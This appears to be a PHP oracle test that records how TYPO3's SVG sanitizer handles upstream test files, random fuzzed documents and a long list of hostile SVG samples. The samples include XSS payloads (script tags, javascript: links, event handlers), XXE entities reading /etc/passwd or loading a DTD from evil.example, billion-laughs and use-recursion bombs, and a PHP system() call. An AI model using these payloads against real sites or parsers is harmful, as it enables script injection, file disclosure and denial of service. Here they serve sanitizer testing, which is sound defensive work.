<?php

declare(strict_types=1);

namespace TYPO3\CMS\RustOracle\Svg;

use PHPUnit\Framework\Attributes\Test;
use TYPO3\CMS\Core\Imaging\Exception\InvalidSvgException;
use TYPO3\CMS\Core\Imaging\Svg\SvgDocumentFactory;
use TYPO3\CMS\Core\Imaging\Svg\SvgDocumentService;
use TYPO3\CMS\Core\Resource\Security\SvgSanitizer;
use TYPO3\TestingFramework\Core\Functional\FunctionalTestCase;

/**
 * Records what SvgSanitizer and SvgDocumentFactory make of SVG documents: the test files of enshrined/svg-sanitize,
 * hostile and broken ones, the SVG files of TYPO3, and documents put together at random from a fixed seed.
 *
 * Usage: Build/Scripts/rustFunctionalOracle.sh crates/svg/oracle/SvgSanitizerOracleTest.php
 */
final class SvgSanitizerOracleTest extends FunctionalTestCase
{
    private const OPEN = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="20">';

    /** @return iterable<string, string> */
    private static function inputs(): iterable
    {
        foreach ([...glob(__DIR__ . '/upstream/*.svg'), ...glob(__DIR__ . '/upstream/*.xml')] as $file) {
            yield 'upstream ' . basename($file) => (string)file_get_contents($file);
        }
        foreach (json_decode((string)file_get_contents(__DIR__ . '/upstream/strings.json'), true) as $index => $string) {
            yield 'string ' . $index => $string;
            yield 'string in a document ' . $index => self::OPEN . preg_replace('#</svg>\s*$#', '', $string) . '</svg>';
        }
        foreach (self::hostileDocuments() as $name => $document) {
            yield $name => $document;
        }
        foreach (self::hostileContents() as $name => $content) {
            yield 'content: ' . $name => self::OPEN . $content . '</svg>';
        }
        mt_srand(20261229);
        for ($index = 0; $index < 2500; $index++) {
            yield 'random ' . $index => self::randomDocument();
        }
        $sources = array_values(array_filter(iterator_to_array((static function (): iterable {
            yield from self::hostileContents();
        })()), static fn(string $content): bool => strlen($content) < 400));
        for ($index = 0; $index < 2500; $index++) {
            $document = self::OPEN . $sources[mt_rand(0, count($sources) - 1)] . $sources[mt_rand(0, count($sources) - 1)] . '</svg>';
            for ($change = mt_rand(1, 3); $change > 0; $change--) {
                $position = mt_rand(0, strlen($document) - 1);
                $document = match (mt_rand(0, 3)) {
                    0 => substr($document, 0, $position) . substr($document, $position + mt_rand(1, 6)),
                    1 => substr($document, 0, $position) . self::one(['<', '>', '&', '"', "'", ' ', '/', '=', ':', '#', "\r\n", "\t", '<!--', '-->', ']]>', '<![CDATA[', '<?', '?>', "\\", '(', ')', ';', 'ä', '&#x', '&amp;', '<use', '</g>']) . substr($document, $position),
                    2 => substr_replace($document, strrev(substr($document, $position, 3)), $position, 3),
                    3 => substr($document, 0, $position) . substr($document, mt_rand(0, $position), mt_rand(1, 40)) . substr($document, $position),
                };
            }
            yield 'changed ' . $index => mb_scrub($document);
        }
    }

    private static function one(array $choices): string
    {
        return $choices[mt_rand(0, count($choices) - 1)];
    }

    private static function randomDocument(): string
    {
        $namespaces = self::one([' xmlns="http://www.w3.org/2000/svg"', ' xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"', ' xmlns="http://www.w3.org/2000/svg" xmlns:XLINK="http://www.w3.org/1999/xlink"', '', ' xmlns:xlink="http://www.w3.org/1999/xlink"', ' xmlns:x="http://www.w3.org/1999/xlink" xmlns:s="http://www.w3.org/2000/svg" xmlns="http://www.w3.org/2000/svg"']);
        return self::one(['', '', '', '<?xml version="1.0"?>', "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n", "<?xml version='1.0' encoding='utf-8' standalone='yes'?>", '<?xml version="1.0" encoding="iso-8859-1"?>', "\n", '<!-- a -->', "<?xml version=\"1.0\"?>\n<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\">\n"])
            . '<svg' . $namespaces . self::randomAttributes() . '>' . self::randomContent(0) . '</svg>' . self::one(['', '', "\n", '<!-- z -->', '<?p x?>']);
    }

    private static function randomContent(int $depth): string
    {
        $content = '';
        for ($count = mt_rand(0, $depth > 3 ? 1 : 4); $count > 0; $count--) {
            if (mt_rand(0, 9) < 4) {
                $content .= self::one([' ', "\n", "\n  ", 'text', ' a &lt; b ', "\r\n", "&#10;", '&#x20;', 'ä', "\t", 'x&amp;y', '<!-- c -->', '<![CDATA[ <b> ]]>', '<![CDATA[]]>', '<?php echo 1 ?>', '<?pi x?>', ']]', '&#13;', "\u{a0}", "\u{2028}"]);
                continue;
            }
            $name = self::one(['g', 'g', 'g', 'use', 'use', 'use', 'path', 'a', 'style', 'title', 'text', 'script', 'foreignObject', 'image', 'rect', 'font', 'USE', 'xlink:use', 's:use', 'defs', 'svg', 'STYLE', 'linearGradient', 'animate', 'set', 'q:g']);
            $inner = strtolower($name) === 'style' ? self::randomCss() . (mt_rand(0, 4) ? '' : self::randomContent($depth + 1)) : self::randomContent($depth + 1);
            $attributes = self::randomAttributes();
            $content .= $inner === '' && mt_rand(0, 1) ? '<' . $name . $attributes . '/>' : '<' . $name . $attributes . '>' . $inner . '</' . $name . '>';
        }
        return $content;
    }

    private static function randomAttributes(): string
    {
        $attributes = [];
        for ($count = mt_rand(0, 4); $count > 0; $count--) {
            $name = self::one(['id', 'id', 'id', 'href', 'href', 'xlink:href', 'xlink:href', 'HrEf', 'xlink:HREF', 'XLINK:href', 'x:href', 'q:href', 'ID', 'class', 'style', 'fill', 'mask', 'onclick', 'onload', 'width', 'd', 'aria-label', 'data-x', 'data-href', 'src', 'srcset', 'color', 'face', 'attributeName', 'values', 'xml:space', 'xml:lang', 'xmlns', 'xmlns:q', 'version', 'viewBox', 'title']);
            $attributes[$name] = match (true) {
                strtolower($name) === 'id' => self::one(['a', 'b', 'c', 'd', 'a b', 'ä', '']),
                str_contains(strtolower($name), 'href') => self::one(['#a', '#b', '#c', '#d', '#a', '#b', '#%61', ' #a', '#', '', '0', '/x.svg#a', 'https://example.com/', 'http://x', '//evil.example/', 'javascript:alert(1)', "java\nscript:x", 'data:image/png;base64,AAAA', 'data:image/svg+xml,x', 'data:text/html,x', 'x.png', 'JaVaScRiPt:1', '&#1;javascript:x', 'mailto:a@b']),
                $name === 'xml:space' => self::one(['preserve', 'default', 'x']),
                $name === 'xmlns' => self::one(['', 'http://www.w3.org/2000/svg', 'http://www.w3.org/1999/xhtml']),
                $name === 'xmlns:q' => self::one(['urn:q', 'http://www.w3.org/1999/xlink', 'http://www.w3.org/2000/svg']),
                $name === 'attributeName' => self::one(['href', 'xlink:HREF', 'x']),
                in_array($name, ['style', 'fill', 'mask'], true) => self::randomCss(),
                default => self::one(['1', 'a', ' a  b ', "a\nb", 'a&#10;b', '&lt;b&gt;', '"', 'ä€', 'https://example.com/x', 'url(#a)', 'javascript:x', 'a, javascript:x', '//x', '\\\\x', "&#9;x", '&quot;']),
            };
        }
        $markup = '';
        foreach ($attributes as $name => $value) {
            $quote = str_contains($value, '"') ? "'" : self::one(['"', '"', "'"]);
            $markup .= self::one([' ', ' ', '  ', "\n"]) . $name . '=' . $quote . str_replace(['<', $quote], ['&lt;', $quote === '"' ? '&quot;' : '&apos;'], $value) . $quote;
        }
        return $markup;
    }

    private static function randomCss(): string
    {
        $css = '';
        for ($count = mt_rand(1, 6); $count > 0; $count--) {
            $css .= self::one(['fill:red', ';', ' ', '}', '.a{', 'url(#a)', 'url(', 'url("', "url( '", 'https://evil.example/x', '//evil', '\\\\', '/x', ')', '"', "'", '@import', '@import url(', '@\\69mport ', '\\75 rl(', '\\2f\\2f', '/*', '*/', '/* x */', 'image-set(', '-webkit-image-set(', '\\', "\n", "\r\n", 'IMAGE-SET (', ' 1x', 'u', 'rl(', 'data:x', 'file:/x', 'ftp:', 'ä', '\\0', '\\110000 ', '\\D800', "\\\n", 'src(', '--u:', '--', 'Kſ', "\t", '(', 'http:', 's:']);
        }
        return str_replace(['&', '<'], ['&amp;', '&lt;'], $css);
    }

    private static function hostileDocuments(): array
    {
        $svg = self::OPEN . '<path d="M0"/></svg>';
        $uses = static function (int $depth, int $width): string {
            $content = '<g id="l0"><path d="M0"/></g>';
            for ($level = 1; $level <= $depth; $level++) {
                $content .= '<g id="l' . $level . '">' . str_repeat('<use xlink:href="#l' . ($level - 1) . '"/>', $width) . '</g>';
            }
            return self::OPEN . $content . '<use href="#l' . $depth . '"/></svg>';
        };
        return [
            'empty' => '', 'zero' => '0', 'space' => ' ', 'text' => 'not xml', 'plain' => $svg, 'half' => '<svg', 'not closed' => self::OPEN,
            'other root' => '<html xmlns="http://www.w3.org/1999/xhtml"><svg/></html>', 'root in capitals' => '<SVG xmlns="http://www.w3.org/2000/svg"/>',
            'root with prefix' => '<svg:svg xmlns:svg="http://www.w3.org/2000/svg"><svg:g/></svg:svg>', 'root in another namespace' => '<svg xmlns="http://www.w3.org/1999/xhtml"><g/></svg>',
            'root without namespace' => '<svg><use href="#a"/><g id="a"/></svg>', 'two roots' => $svg . $svg, 'text behind' => $svg . 'x', 'space behind' => $svg . "\n\n ",
            'empty root' => '<svg/>', 'only a comment' => '<!-- x -->', 'comment before and behind' => '<!--a-->' . $svg . '<!--b-->',
            'byte order mark' => "\xEF\xBB\xBF" . $svg, 'declaration' => '<?xml version="1.0"?>' . $svg, 'declaration with encoding' => "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n" . self::OPEN . '<text>ä€😀</text><path data-ä="ä"/></svg>',
            'without encoding' => self::OPEN . '<text>ä€😀</text><path data-ä="ä" class="€"/></svg>',
            'space before the declaration' => ' <?xml version="1.0"?>' . $svg, 'latin 1' => "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?>" . self::OPEN . "<text class=\"\xe4\">\xfc &#8364;</text></svg>",
            'latin 1 in lower case' => "<?xml version='1.0' encoding='iso-8859-1' standalone='no'?>" . self::OPEN . "<text>\xfc\x80</text></svg>",
            'ascii' => '<?xml version="1.0" encoding="US-ASCII"?>' . self::OPEN . '<text>&#228;</text></svg>',
            'invalid utf-8' => self::OPEN . "<text>\xe4</text></svg>", 'overlong utf-8' => self::OPEN . "<text>\xc0\xbcscript></text></svg>", 'surrogate in utf-8' => self::OPEN . "<text>\xed\xa0\x80</text></svg>",
            'utf-16' => "\xFF\xFE" . mb_convert_encoding($svg, 'UTF-16LE'), 'utf-16 with a dtd' => "\xFF\xFE" . mb_convert_encoding('<!DOCTYPE svg [<!ENTITY x "y">]>' . $svg, 'UTF-16LE'), 'utf-16 without a mark' => mb_convert_encoding('<?xml version="1.0" encoding="UTF-16"?>' . $svg, 'UTF-16BE'),
            'utf-32' => "\x00\x00\xFE\xFF" . mb_convert_encoding($svg, 'UTF-32BE'), 'utf-7' => '<?xml version="1.0" encoding="UTF-7"?><svg>+ADw-script+AD4-</svg>', 'windows-1252' => '<?xml version="1.0" encoding="windows-1252"?>' . self::OPEN . "<text>\x80</text></svg>",
            'unknown encoding' => '<?xml version="1.0" encoding="x"?>' . $svg, 'ebcdic' => "\x4C\x6F\xA7\x94\x93", 'declared utf-16 as ascii' => '<?xml version="1.0" encoding="UTF-16"?>' . $svg,
            'version 1.1' => '<?xml version="1.1"?>' . $svg, 'version 2' => '<?xml version="2.0"?>' . $svg, 'no version' => '<?xml encoding="UTF-8"?>' . $svg, 'empty encoding' => '<?xml version="1.0" encoding=""?>' . $svg, 'encoding first' => '<?xml encoding="UTF-8" version="1.0"?>' . $svg, 'wrong standalone' => '<?xml version="1.0" standalone="x"?>' . $svg,
            'nul byte' => self::OPEN . "<text>a\0b</text></svg>", 'nul byte behind' => $svg . "\0", 'control character' => self::OPEN . "<text>\x01</text></svg>", 'not a character' => self::OPEN . "<text>\u{ffff}</text></svg>",
            'dtd' => '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">' . $svg,
            'dtd in lower case' => '<!doctype svg>' . $svg, 'dtd twice' => '<!DOCTYPE svg><!DOCTYPE svg>' . $svg, 'dtd not closed' => '<!DOCTYPE svg [' . $svg,
            'xxe' => '<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]>' . self::OPEN . '<text>&x;</text></svg>',
            'xxe with a parameter entity' => '<!DOCTYPE svg [<!ENTITY % x SYSTEM "http://evil.example/x.dtd"> %x;]>' . $svg,
            'billion laughs' => '<!DOCTYPE svg [<!ENTITY a "ha"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;">]>' . self::OPEN . '<text>&c;</text></svg>',
            'dtd in a dtd' => '<!DOC<!DOCTYPE x>TYPE svg [<!ENTITY x "y">]>' . $svg, 'dtd in a comment' => '<!-- <!DOCTYPE x> -->' . $svg, 'dtd in text' => self::OPEN . '<![CDATA[<!DOCTYPE x>]]></svg>',
            'dtd with attributes' => '<!DOCTYPE svg [<!ATTLIST path onclick CDATA "alert(1)">]>' . $svg, 'dtd with quotes' => '<!DOCTYPE svg SYSTEM ">[" [ <!-- ]> --> <!ENTITY a "]>"> ]>' . $svg,
            'php' => '<?php system("id"); ?>' . $svg, 'php in php' => '<?p<?php x ?>hp y ?>' . $svg, 'short php' => $svg . '<?= 1 ?>', 'php over lines' => "<?php\n1 ?>" . $svg, 'php in an attribute' => self::OPEN . '<path class="<?php x ?>"/></svg>', 'php without content' => '<?php?>' . $svg, 'asp' => self::OPEN . '<% x %></svg>',
            'depth 255' => '<svg>' . str_repeat('<g>', 254) . str_repeat('</g>', 254) . '</svg>', 'depth 256' => '<svg>' . str_repeat('<g>', 255) . str_repeat('</g>', 255) . '</svg>', 'depth 257' => '<svg>' . str_repeat('<g>', 256) . str_repeat('</g>', 256) . '</svg>', 'depth 5000' => '<svg>' . str_repeat('<g>', 4999) . str_repeat('</g>', 4999) . '</svg>',
            'depth 258' => '<svg>' . str_repeat('<g>', 257) . str_repeat('</g>', 257) . '</svg>', 'depth 258 with an empty element' => '<svg>' . str_repeat('<g>', 256) . '<path/>' . str_repeat('</g>', 256) . '</svg>', 'many attributes' => '<svg ' . implode(' ', array_map(static fn(int $i): string => 'data-a' . $i . '="1"', range(1, 4096))) . '/>', 'too many attributes' => '<svg ' . implode(' ', array_map(static fn(int $i): string => 'data-a' . $i . '="1"', range(1, 4097))) . '/>',
            'laughs with use' => $uses(6, 3), 'more laughs with use' => $uses(8, 4), 'chain of 14' => $uses(13, 1), 'chain of 15' => $uses(14, 1), 'chain of 16' => $uses(15, 1), 'chain of 17' => $uses(16, 1), 'chain of 40' => $uses(40, 1), 'threshold 999' => $uses(1, 999), 'threshold 1000' => $uses(1, 1000), 'threshold 1001' => $uses(1, 1001),
            'wide' => self::OPEN . str_repeat('<rect width="1"/>', 20000) . '</svg>',
            'large' => self::OPEN . '<path d="' . str_repeat('M0 0L1 1', 250000) . '"/><text>' . str_repeat('x y ', 250000) . '</text></svg>',
            'text over the limit' => self::OPEN . '<text>' . str_repeat('x', 10000001) . '</text></svg>',
            'attribute over the limit' => self::OPEN . '<path d="' . str_repeat('x', 10000001) . '"/></svg>',
            'long name' => self::OPEN . '<g data-' . str_repeat('x', 50001) . '="1"/></svg>',
        ];
    }

    private static function hostileContents(): array
    {
        $contents = [];
        foreach ([
            '<script>alert(1)</script>', '<SCRIPT/>', '<g><script xlink:href="x"/></g>', '<path onclick="x"/>', '<path ONLOAD="x" onLoad="y" d="M0"/>', '<foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><script/></body></foreignObject>',
            '<iframe src="x"/>', '<handler/>', '<set attributeName="href" to="javascript:x"/>', '<animate attributeName="xlink:href" values="javascript:x"/>', '<animate attributeName="x" from="javascript:x" to="1"/>', '<a><set attributeName="hr&#101;f"/></a>',
            '<a href="javascript:alert(1)">x</a>', '<a xlink:href="javascript:alert(1)">x</a>', '<a href=" javascript:x"/>', '<a href="java&#9;script:x"/>', '<a href="&#x6a;avascript:x"/>', '<a href="JAVASCRIPT:x"/>', '<a href="vbscript:x"/>', '<a href="data:text/html,x"/>', '<a href="data:image/svg+xml;base64,x"/>', '<image href="data:image/png;base64,x"/>', '<image href="data:image/jpeg;base64,x"/>', '<image href="data:img/gif,x"/>', '<image href="DATA:image/png,x"/>', '<a href="//evil.example"/>', '<a href="https://example.com"/>', '<a href="/local"/>', '<a href="\\\\evil"/>', '<a href="file:///etc/passwd"/>', '<a href="0"/>', '<a href=""/>', '<a href="x.svg"/>', '<a href="#x"/>',
            '<a HREF="#a" href="#b" xlink:HREF="#c"/>', '<a XLINK:href="#a"/>', '<a xmlns:XLINK="http://www.w3.org/1999/xlink" XLINK:HREF="#a"/>', '<a xmlns:q="http://www.w3.org/1999/xlink" q:href="javascript:x"/>', '<a xmlns:q="http://www.w3.org/1999/xlink" q:href="#x"/>', '<a xmlns:q="urn:q" q:href="javascript:x"/>', '<a xmlns:xlink="urn:q" xlink:href="#x"/>',
            '<use href="#a"/><g id="a"/>', '<use href="x.svg#a"/>', '<use xlink:href="https://evil.example/x.svg#a"/>', '<use href="//evil/x.svg#a"/>', '<g id="a"><use href="#a"/></g>', '<g id="a"><use href="#b"/></g><g id="b"><use href="#a"/></g><use href="#a"/>', '<use id="a" href="#a"/>', '<g id="a"><g><use href="#%61"/></g></g>', '<g id="a"><use href=" #a"/></g>', '<g id="a"><use href="&#10;#a"/></g>', '<use href="#missing"/>', '<use/>', '<USE href="#a"/><g id="a"/>', '<use xmlns="" href="#a"/>', '<g id="a"/><g id="a"/><use href="#a"/>', '<g id="a"/><g id="a"/>', '<g ID="a"/>', '<g id="a"><use href="#b"/></g><g id="b"><g id="c"><use href="#a"/></g></g><use href="#c"/>', '<use HrEf="#a"/><g id="a"><use xlink:HREF="#a"/></g>',
            '<style>a{fill:url(https://evil.example/x)}</style>', '<style>@import "https://evil.example/x.css";</style>', '<style>@import url(x.css);b{}</style>', '<style>@\\69mport url(//evil)</style>', '<style>a{fill:url(#a)}</style>', '<style><![CDATA[ a > b { fill: red } ]]></style>', "<style>\n a { fill: red }\n</style>", '<style>a{b:url(/**///evil)}</style>', '<style>uurl(//a)rl(//b)</style>', '<style>a{b:image-set("//x" 1x)}</style>', '<style>a{b:"https://x"}</style>', '<style>a<g/>b</style>', '<style/>', '<style></style>', '<style type="text/css">.a\\:b{}</style>', '<style>a{b:url("https://x)}</style>', '<style>@IMPORT url(x)</style>', "<style>a{b:url(\x7f//evil)}</style>", '<style>ä{b:url(//evil)}</style>', '<style>u&#x72;l(//evil)</style>',
            '<path style="fill:url(//evil)"/>', '<path style="fill:url(#a)"/>', '<path fill="url(https://x)"/>', '<path fill="\\75 rl(//x)"/>', '<path style="@import x"/>', '<path mask="url(&quot;//x&quot;)"/>', '<path style="b:&quot;//x&quot;"/>', '<image src="https://x"/>', '<image srcset="a.png 1x"/>', '<image src="a.png"/>', '<path class="javascript:x"/>', '<path d="javascript:x"/>', '<path data-x="javascript:x"/>', '<path data-x="https://x"/>', '<path aria-label="//x"/>', '<path values="a;javascript:x"/>', '<path values="java&#9;script:x"/>', '<image src="java&#10;script:x"/>', '<image src="&#127;vbscript:x"/>', '<path values=" data:text/html,x"/>', '<path values="data:image/svg+xml,x"/>', '<path class="a" CLASS="b"/>',
            '<font color="red"/>', '<font FACE="a"/>', '<font id="a"/>', '<!-- comment -->', '<g><!-- <script> --></g>', '<?xml-stylesheet href="x"?>', '<g><?pi?></g>', '<![CDATA[<script>]]>', '<g><![CDATA[a]]>b<![CDATA[c]]></g>', '<text>a<![CDATA[]]></text>',
            '<g>a</g><g> </g><g>  <g/>  </g>', "\n  <g>\n    <path/>\n  </g>\n", "\r\n<g>\r\n<path/>\r\n</g>\r\n", '<text>a <tspan>b</tspan> <tspan>c</tspan></text>', "<text>\n<tspan>b</tspan>\n<tspan>c</tspan>\n</text>", '<g xml:space="preserve"> <path/> </g>', '<g xml:space="preserve"><g> <path/></g></g>', '<g xml:space="default"> <path/> </g>', '<g> &#32; <path/></g>', '<g> &#32;</g>', '<g><path/> &amp; <path/></g>', '<g> <!-- a --> <path/> </g>', "<g>\t<path/>\t</g>", '<g><![CDATA[ ]]><path/> </g>', "<g>a\n<path/> <path/></g>",
            '<path class="a  b&#10;c&#9;d"/>', "<path class=\"a\nb\tc\r\nd\"/>", '<path class=\'a"b\'/>', '<path class="a&apos;b"/>', '<path class="&lt;&gt;&amp;&quot;"/>', '<text>&lt;&gt;&amp;&quot;&apos;</text>', '<text>a&#13;b</text>', '<text>&#160;&#xA0; </text>', '<text>&nbsp;</text>', '<text>&#0;</text>', '<text>&#xFFFF;</text>', '<text>&#x110000;</text>', '<text>&#x;</text>', '<text>&;</text>', '<text>& </text>', '<text>a > b ]] ></text>', '<text>]]></text>', '<path class="a<b"/>', '<path class="a>b"/>', '<path class="&#65"/>',
            '<path class=a/>', '<path class/>', '<path class="a"class="b"/>', '<path class="a" class="b"/>', '<path class="a"id="b"/>', '<path class = "a" />', '<path/ >', '< path/>', '<g></G>', '<g></g >', '<g></ g>', '<g><path></g></path>', '<1/>', '<g:/>', '<:g/>', '<a:b:c/>', '<path a:="1"/>', '<path :a="1"/>', '<path a:b:c="1"/>', '<q:g/>', '<q:g xmlns:q="urn:q"/>', '<q:g xmlns:q="http://www.w3.org/2000/svg"><q:use href="#a"/></q:g>', '<q:style xmlns:q="http://www.w3.org/2000/svg">@import x</q:style>', '<g xmlns:q=""/>', '<g xmlns:xml="urn:x"/>', '<g xmlns:xml="http://www.w3.org/XML/1998/namespace"/>', '<g xmlns:xmlns="urn:x"/>', '<g xmlns="http://www.w3.org/2000/xmlns/"/>', '<g xmlns="a b"/>', '<g xmlns:a="urn:x" xmlns:b="urn:x" a:c="1" b:c="2"/>', '<g xmlns="http://www.w3.org/2000/svg"/>', '<g xmlns:xlink="http://www.w3.org/1999/xlink"/>', '<g xmlns=""><path/></g>', '<g xmlns:a="1" xmlns:a="2"/>', '<g xmlns="http://www.w3.org/1999/xhtml"><path/></g>',
            '<!-- a -- b -->', '<!-->', '<!--a--->', '<!-- a', '<!x>', '<![CDATA[a', '<?xml version="1.0"?>', '<?XML a?>', '<?Xml?>', '<? a?>', '<?a', '<?a b? >?>', '<g ä="1"/>', '<ä/>', '<text>a' . "\u{85}\u{2028}\u{feff}" . 'b</text>', '<g data-a.b_c-d="1" data-="2" aria-="3"/>', '<text xml:lang="de" xml:id="a" xml:foo="b">x</text>', '<title>&lt;script&gt;</title>', '<desc><image src="x" onerror="y"/></desc>', '<mesh/>', '<feImage href="https://x"/>', '<feImage xlink:href="#a"/>', '<svg><svg/></svg>', '<metadata><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"/></metadata>',
        ] as $content) {
            $contents[$content] = $content;
        }
        return $contents;
    }

    #[Test]
    public function record(): void
    {
        $sanitizer = new SvgSanitizer();
        $factory = new SvgDocumentFactory($sanitizer);
        $service = new SvgDocumentService();
        $short = static fn(string $text): string => match (true) {
            strlen($text) > 6000 => 'sha1:' . sha1($text),
            preg_match('//u', $text) !== 1 => 'base64:' . base64_encode($text),
            default => $text,
        };
        $lines = [];
        $record = static function (array $row) use (&$lines): void {
            $lines[] = json_encode($row, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_LINE_TERMINATORS | JSON_THROW_ON_ERROR);
        };
        $results = static function (string $svg) use ($sanitizer, $factory, $service, $short): array {
            $inline = [];
            foreach ([false, true] as $removeLinks) {
                try {
                    $document = $factory->fromStringAndSanitize($svg, $removeLinks);
                    $inline[] = $short($service->toInlineMarkup($document));
                    $xml = $short($service->toXml($document));
                } catch (InvalidSvgException $exception) {
                    $inline[] = $exception->getCode();
                    $xml = $exception->getCode();
                }
            }
            return [$short($sanitizer->sanitizeContent($svg)), $short($sanitizer->sanitizeContent($svg, true)), $xml, ...$inline];
        };
        foreach (self::inputs() as $name => $svg) {
            $input = strlen($svg) > 20000 ? 'generated:' . strlen($svg) : $short($svg);
            if (str_starts_with($input, 'sha1:')) {
                $input = $svg;
            }
            $record([(string)$name, $input, ...$results($svg)]);
        }
        $files = [];
        foreach (new \RecursiveIteratorIterator(new \RecursiveDirectoryIterator(ORIGINAL_ROOT . 'typo3/sysext', \FilesystemIterator::SKIP_DOTS)) as $file) {
            if ($file->getExtension() === 'svg') {
                $files[] = $file->getPathname();
            }
        }
        sort($files);
        foreach ($files as $file) {
            $results_ = array_map(static fn(string|int $result): string|int => is_int($result) || str_starts_with($result, 'sha1:') ? $result : 'sha1:' . sha1($result), $results((string)file_get_contents($file)));
            $record(['file', substr($file, strlen(ORIGINAL_ROOT)), ...$results_]);
        }
        file_put_contents(__DIR__ . '/../tests/fixtures/sanitized.json', "[\n" . implode(",\n", $lines) . "\n]\n");
        self::assertGreaterThan(5000, count($lines));
    }
}
